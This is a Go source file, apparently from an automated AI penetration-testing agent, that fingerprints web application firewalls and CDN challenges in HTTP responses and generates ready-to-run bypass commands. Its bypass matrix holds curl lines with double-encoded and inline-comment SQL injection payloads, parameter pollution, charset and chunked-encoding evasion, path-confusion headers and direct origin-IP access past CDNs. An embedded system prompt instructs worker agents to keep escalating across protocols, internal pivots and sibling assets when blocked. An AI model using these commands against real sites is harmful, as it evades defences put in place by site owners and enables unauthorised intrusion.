package wafcore

import (
	"fmt"
	"regexp"
	"sort"
	"strings"
)

// L5 · 拦截识别与绕过决策（wafcore）
//
// 独立成包，因为两边都要用：
//   - agent（worker prompt）需要「拦截处置铁律 + 提示文案」；
//   - guard（PostToolUse hook）需要「判拦截 + 出矩阵」，而 agent 已经 import guard，
//     反向 import 会成环。
// 所以把纯函数放在最底层 wafcore，agent 与 guard 都只依赖它。
//
// 三段：
//   1. DetectInterception —— 从一次响应（状态码 / 头 / 正文）判出拦截类型与厂商；
//   2. BypassPlan —— 按类型给有序变形矩阵（每条 = 改一个变量 + 可直接跑的命令）；
//   3. EscalationPath —— 同一路连续被拦时的换层路径。
//
// 约束：纯函数、零 IO、零状态；输出必须是可直接跑的命令，不是策略描述；
// 判拦截必须给判据证据（哪条头/哪段正文/哪个状态码）。

// Interception 是一次拦截判定结果。
type Interception struct {
	Kind       string   // waf | cdn-challenge | rate-limit | ip-ban | geo | captcha | block-page | none
	Vendor     string   // cloudflare | akamai | imperva | f5 | aws-waf | aliyun | tencent | sinesafe | safedog | 360waf | modsecurity | ...
	Confidence string   // observed（看到明确指纹）| inferred（靠状态码+泛化特征）
	Evidence   []string // 判据：哪条头/哪段正文/哪个状态码
	Retryable  bool     // 换参数/换路径是否有意义（ip-ban 时 false）
}

// 厂商指纹：在 头 或 正文（小写）里搜到即命中。顺序即优先级，先判到就停。
var vendorFingerprints = []struct {
	vendor string
	needle []string
}{
	{"cloudflare", []string{"cf-ray", "cf-mitigated", "__cf_bm", "cloudflare", "just a moment", "attention required! | cloudflare", "checking your browser"}},
	{"akamai", []string{"akamai-ghost", "ak_bmsc", "_abck", "reference #18.", "akamai reference"}},
	{"imperva", []string{"incapsula", "_incap_ses", "visid_incap", "incident id"}},
	{"f5", []string{"bigipserver", "the requested url was rejected"}},
	{"aws-waf", []string{"x-amzn-waf", "awselb", "aws-waf-token"}},
	{"aliyun", []string{"errors.aliyun.com", "aliyun_waf", "acw_sc__v2", "aliyungfw"}},
	{"tencent", []string{"waf.tencent", "tencent_waf", "waf.qq.com"}},
	{"safedog", []string{"safedog"}},
	{"sinesafe", []string{"sinesafe", "sinasafe"}},
	{"360waf", []string{"wangzhan.360", "360wzws", "360waf"}},
	{"modsecurity", []string{"mod_security", "modsecurity", "not acceptable!"}},
	{"wallarm", []string{"wallarm"}},
	{"sucuri", []string{"sucuri_cloudproxy", "sucuri website firewall"}},
}

var blockBodyPatterns = []string{
	"access denied", "request blocked", "blocked by", "forbidden", "not acceptable",
	"security policy", "has been blocked", "suspicious activity",
	"your ip has been", "ip 已被", "拦截", "非法请求", "安全防护", "禁止访问",
	"请求被拒绝", "访问受限", "人机验证", "验证您是真人",
}

var rateLimitPatterns = []string{"too many requests", "rate limit", "访问过于频繁", "请求过于频繁", "频率限制", "slow down"}

var captchaPatterns = []string{"recaptcha", "hcaptcha", "geetest", "滑动验证", "captcha", "turnstile"}

// NormalizeResp 把一次响应压成判定所需的三个面：状态码、头流（小写）、正文（小写，截 8KB）。
func NormalizeResp(status int, header map[string]string, body string) (int, string, string) {
	var b strings.Builder
	keys := make([]string, 0, len(header))
	for k := range header {
		keys = append(keys, k)
	}
	sort.Strings(keys) // 稳定输出，便于测试与日志比对
	for _, k := range keys {
		b.WriteString(strings.ToLower(k))
		b.WriteString(": ")
		b.WriteString(strings.ToLower(header[k]))
		b.WriteString("\n")
	}
	bodyLower := strings.ToLower(body)
	if len(bodyLower) > 8192 {
		bodyLower = bodyLower[:8192]
	}
	return status, b.String(), bodyLower
}

// DetectInterception 判一次响应是否被拦、被谁拦、能不能重试。
func DetectInterception(status int, header map[string]string, body string) Interception {
	status, head, bodyLower := NormalizeResp(status, header, body)
	hay := head + "\n" + bodyLower
	in := Interception{Kind: "none", Confidence: "observed", Retryable: true}

	// ① 厂商指纹
	for _, fp := range vendorFingerprints {
		for _, n := range fp.needle {
			if strings.Contains(hay, n) {
				in.Vendor = fp.vendor
				in.Evidence = append(in.Evidence, "fingerprint: "+n)
				break
			}
		}
		if in.Vendor != "" {
			break
		}
	}

	// ② 状态码分流
	switch {
	case status == 429:
		in.Kind = "rate-limit"
		in.Evidence = append(in.Evidence, "status 429")
	case status == 407:
		in.Kind = "block-page"
		in.Evidence = append(in.Evidence, "status 407")
	case status == 1020 || status == 1015 || status == 1010:
		in.Kind = "cdn-challenge"
		in.Evidence = append(in.Evidence, fmt.Sprintf("status %d (cloudflare)", status))
	case status == 403 || status == 406 || status == 418 || status == 501:
		in.Kind = "block-page"
		in.Evidence = append(in.Evidence, fmt.Sprintf("status %d", status))
	case status == 503:
		in.Kind = "block-page"
		in.Evidence = append(in.Evidence, "status 503")
	case status == 0:
		in.Kind = "ip-ban"
		in.Evidence = append(in.Evidence, "no response (connection reset / timeout)")
		in.Confidence = "inferred"
	}

	// ③ 正文/头语义覆盖
	for _, p := range rateLimitPatterns {
		if strings.Contains(bodyLower, p) {
			in.Kind = "rate-limit"
			in.Evidence = append(in.Evidence, "body: "+p)
			break
		}
	}
	// 备注：rate-limit 与 captcha 的正文判据保留在 2xx 上也生效 ——
	// Cloudflare 的挑战页与限流页常以 200 返回（`cf-mitigated` 只在部分套餐出现），
	// 而 "too many requests" / "geetest" 这类词极少出现在正常业务正文里。
	for _, p := range captchaPatterns {
		if strings.Contains(bodyLower, p) {
			if in.Kind == "none" || in.Kind == "block-page" {
				in.Kind = "captcha"
			}
			in.Evidence = append(in.Evidence, "body: "+p)
			break
		}
	}
	if strings.Contains(head, "cf-mitigated") || strings.Contains(head, "cf-chl") {
		in.Kind = "cdn-challenge"
		in.Evidence = append(in.Evidence, "header: cf-mitigated/cf-chl")
	}
	if in.Kind == "none" && status >= 300 {
		// 泛化正文判据只在【非 2xx】时生效：正常页面里出现 "forbidden"/"安全防护"
		// 这类词（文档、博客、报错页）非常常见，200 上用它会把正常响应误判成拦截。
		for _, p := range blockBodyPatterns {
			if strings.Contains(bodyLower, p) {
				in.Kind = "block-page"
				in.Evidence = append(in.Evidence, "body: "+p)
				if in.Confidence == "observed" && in.Vendor == "" {
					in.Confidence = "inferred"
				}
				break
			}
		}
	}

	// ④ 可重试性
	switch in.Kind {
	case "ip-ban":
		in.Retryable = false
	case "captcha", "cdn-challenge":
		in.Retryable = true
	}
	if in.Kind == "none" {
		in.Evidence = nil
		in.Confidence = "observed"
	}
	return in
}

// IsIntercepted 便捷判定。
func (i Interception) IsIntercepted() bool { return i.Kind != "" && i.Kind != "none" }

// Summary 一行摘要，直接进 activity / prompt。
func (i Interception) Summary() string {
	if !i.IsIntercepted() {
		return "未被拦截"
	}
	v := i.Vendor
	if v == "" {
		v = "unknown"
	}
	return fmt.Sprintf("拦截：%s / 厂商 %s / 置信 %s / 可重试 %v / 判据 %s",
		i.Kind, v, i.Confidence, i.Retryable, strings.Join(i.Evidence, "; "))
}

// BypassStep 是一条绕过动作。
type BypassStep struct {
	Var  string // 本次只改这一个变量：tls | ip | ua | method | encoding | path | param | charset | payload | protocol | route
	Cmd  string // 可直接复制的命令（含 T/ORIGIN_IP 占位符）
	Why  string // 为什么这条可能过（一句话）
	Cost int    // 1=零成本（改头）2=低成本（改编码）3=高成本（换出口/换协议）
}

// BypassPlan 按拦截类型给有序矩阵：先零成本，再高成本。
func BypassPlan(in Interception) []BypassStep {
	if !in.IsIntercepted() {
		return nil
	}
	var out []BypassStep
	add := func(v, cmd, why string, cost int) {
		out = append(out, BypassStep{Var: v, Cmd: cmd, Why: why, Cost: cost})
	}

	// 公共对照：确认是拦截还是目标本身如此
	add("baseline",
		`curl -s -o /dev/null -w 'browser=%{http_code} size=%{size_download}\n' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36' 'https://T/' `+
			`&& curl -s -o /dev/null -w 'curl   =%{http_code} size=%{size_download}\n' 'https://T/'`,
		"两次差异大 = 按 UA/指纹拦，不是目标真实响应", 1)

	switch in.Kind {
	case "rate-limit":
		add("cadence",
			`for i in $(seq 1 3); do curl -s -o /dev/null -w "%{http_code} %{time_total}\n" 'https://T/'; sleep 8; done`,
			"量出恢复窗口：连续 3 次间隔 8s，看第几次回到 200", 1)
		add("ip",
			`curl -s -o /dev/null -w '%{http_code}\n' -x socks5h://127.0.0.1:1080 'https://T/'`,
			"换出口验证是 IP 级还是会话级：换出口立刻 200 = IP 级", 3)
		add("param",
			`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/?_t='$(date +%s%N)`,
			"加随机参数绕缓存/计数键（有的 WAF 按完整 URL 计数）", 1)

	case "ip-ban":
		add("ip",
			`curl -s -o /dev/null -w '%{http_code}\n' -x socks5h://127.0.0.1:1080 'https://T/'`,
			"IP 已被封：唯一有效动作是换出口；同 IP 重打只会延长封禁", 3)
		add("protocol",
			`curl -s -o /dev/null -w '%{http_code}\n' --http1.0 'https://T/'`,
			"有的封禁按 TLS 会话/JA3 记，降 http1.0 同出口再试一次；仍 0 则确认是 IP 层", 2)

	case "cdn-challenge", "captcha":
		add("tls",
			`python3 -c "from curl_cffi import requests as r;print('code',r.get('https://T/',impersonate='chrome124',timeout=10).status_code)"`,
			"Cloudflare/Akamai 主要看 JA3/JA4：curl_cffi 用真 Chrome 的 ClientHello，多数 managed challenge 直接放行", 2)
		add("ua",
			`curl -s -o /dev/null -w '%{http_code}\n' -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36' -H 'Accept-Language: zh-CN,zh;q=0.9' -H 'Accept: text/html,application/xhtml+xml' 'https://T/'`,
			"补全 UA + Accept-Language + Accept：只改 UA 不改语言是常见漏项", 1)
		add("protocol",
			`curl -s -o /dev/null -w '%{http_code}\n' --http2 'https://T/'`,
			"强制 HTTP/2：部分规则只在 h2 下生效（首部顺序与伪头）", 1)
		add("route",
			`curl -s -o /dev/null -w '%{http_code}\n' -k -H 'Host: T' 'https://ORIGIN_IP/'`,
			"绕 CDN 直打源站：拿到源站即绕过整个挑战层（先确认源站可达）", 3)

	case "block-page":
		switch {
		case strings.Contains(in.Vendor, "modsecurity"):
			add("encoding",
				`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/?id=1%2527%2520OR%25201%253D1'`,
				"CRS 规则常只解一层 URL 编码：双编码绕过匹配、后端解回单层", 2)
			add("method",
				`curl -s -o /dev/null -w '%{http_code}\n' -X PUT --data-binary 'id=1%27' 'https://T/'`,
				"换方法：不少规则只覆盖 GET/POST", 2)
			add("charset",
				`curl -s -o /dev/null -w '%{http_code}\n' -H 'Content-Type: application/x-www-form-urlencoded; charset=ibm037' --data-binary $'\xe5\xc4\xd6\xd4' 'https://T/'`,
				"非 UTF-8 字符集让 ASCII 词面匹配失效，后端按声明字符集解码", 3)
			add("protocol",
				`curl -s -o /dev/null -w '%{http_code}\n' -H 'Transfer-Encoding: chunked' --data-binary 'id=1%27' 'https://T/'`,
				"分块传输：部分 WAF 默认不做 full body inspection", 2)
		case in.Vendor == "aliyun" || in.Vendor == "tencent" || in.Vendor == "safedog" || in.Vendor == "sinesafe" || in.Vendor == "360waf":
			add("param",
				`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/?id=1&id=1%20and%201=1'`,
				"重复参数：WAF 取第一个、后端取最后一个（参数污染）", 2)
			add("payload",
				`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/?id=1/*!50000and*/1=1'`,
				"MySQL 内联注释：规则不匹配关键字，数据库会执行", 2)
			add("encoding",
				`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/?id=1%20%61nd%201=1'`,
				"关键字逐字节 URL 编码，规则匹配不到明文关键字", 2)
		default:
			add("encoding",
				`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/?id=1%2527'`,
				"双编码：先过规则、后端再解一层；多数正则规则集都有这个洞", 2)
			add("method",
				`curl -s -o /dev/null -w '%{http_code}\n' -X PUT --data-binary 'id=1%27' 'https://T/'`,
				"换方法：PUT/PATCH/OPTIONS 常走不同规则集", 2)
			add("path",
				`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/.;/../' -H 'X-Original-URL: /'`,
				"路径混淆 + X-Original-URL：代理按混淆路径放行、按头里的原路径路由", 3)
			add("protocol",
				`curl -s -o /dev/null -w '%{http_code}\n' -H 'Transfer-Encoding: chunked' --data-binary 'id=1%27' 'https://T/'`,
				"分块传输：部分 WAF 不做 full body inspection", 2)
		}
	}

	add("route",
		`curl -s -o /dev/null -w '%{http_code}\n' 'https://T/index.php%3Fid=1'`,
		"路径内编码问号：CDN 按 /index.php 处理、后端按 /index.php?id=1 解析", 2)
	add("route",
		`dig +short T @1.1.1.1; nslookup T 8.8.8.8 | tail -5`,
		"拿真实解析：多 A 记录 / 绕开本地 DNS，直接对源站打（换链路而不是换 payload）", 2)

	sort.SliceStable(out, func(i, j int) bool { return out[i].Cost < out[j].Cost })
	return out
}

// RenderBypassPlan 把矩阵渲染成 worker 能直接照抄的文本块。
func RenderBypassPlan(in Interception, steps []BypassStep) string {
	if len(steps) == 0 {
		return ""
	}
	var b strings.Builder
	b.WriteString("\n\n【L5 拦截绕过矩阵（本响应判定：")
	b.WriteString(in.Summary())
	b.WriteString("）】\n按顺序试，每条只改一个变量；某条过了就停，别叠加：\n")
	for i, s := range steps {
		b.WriteString(fmt.Sprintf("%d. [改 %s · 成本 %d] %s\n    为什么：%s\n", i+1, s.Var, s.Cost, s.Cmd, s.Why))
	}
	b.WriteString("判据：code=200 且响应体不再是拦截页 → 该条生效，继续原 payload；连续 3 条都 403/0 → 该入口硬封，换层。\n")
	return b.String()
}

// EscalationPath 描述「同一入口连续被拦」时该换什么，按顺序。
var EscalationPath = []string{
	"换入口：同目标别的 path/method/参数位；优先打不在 WAF 规则里的旧版路径（/api/v1/ vs /api/v2/、/old/、/backup/）",
	"换协议：HTTP/1.1 ↔ HTTP/2 ↔ WebSocket（wss 握手常不过正文规则）",
	"换层：直打源站 IP（绕 CDN）；或经内网跳板访问（WAF 只拦边界）",
	"换载体：把注入放进 header（X-Forwarded-For / Referer / Cookie / 文件名 / JSON 深层键），规则常漏头",
	"换时序：分块慢速（每 2s 一个 chunk）；或先建立合法会话再打（已认证流量白名单更宽）",
	"换目标同类：同指纹的兄弟资产（同 C 段、同证书、同 favicon hash）规则往往更松",
}

// RenderEscalation 渲染升级路径。
func RenderEscalation() string {
	var b strings.Builder
	b.WriteString("\n\n【L5 硬封升级路径（同一入口连续 3 次被拦时按此走，不要在同一入口耗）】\n")
	for i, p := range EscalationPath {
		b.WriteString(fmt.Sprintf("%d. %s\n", i+1, p))
	}
	b.WriteString("每次换层都要写一条 record_fact（换了什么、结果如何），让规划者知道哪层是通的。\n")
	return b.String()
}

// HintBlock 是常驻的拦截处置铁律（worker system 尾部）。
const HintBlock = `

【L5 拦截处置铁律】
1. 任何一次请求返回 403 / 406 / 418 / 429 / 503 / 0（连接重置）、或响应体出现 CF 挑战页 / "Access Denied" / "拦截" / 验证码，**先判拦截再判目标**：不要立刻认定"没这个路径"或"注入不存在"。
2. 判定后按【拦截绕过矩阵】逐条试，每条只改一个变量；某条 code=200 就停，不要叠加。
3. 同一入口连续 3 条矩阵项都失败 → 判定硬封，按【升级路径】换入口/换协议/换层/换载体，**不要在同一个 URL 上重试第 4 次**。
4. 每次拦截都要写进 evidence.txt（状态码 + 命中的那条判据），并在 fact 里点明"被 X 拦、已换 Y"。
5. 换层成功后立刻把"哪一层是通的"写回 fact —— 这是给其他 worker 省时间的最高价值情报。`

// Prompt 返回恒定的拦截处置提示块。
func Prompt() string { return HintBlock }

// 编译期占位：保证 regexp 被使用（后续若要加正则判据可直接用）。
var _ = regexp.MustCompile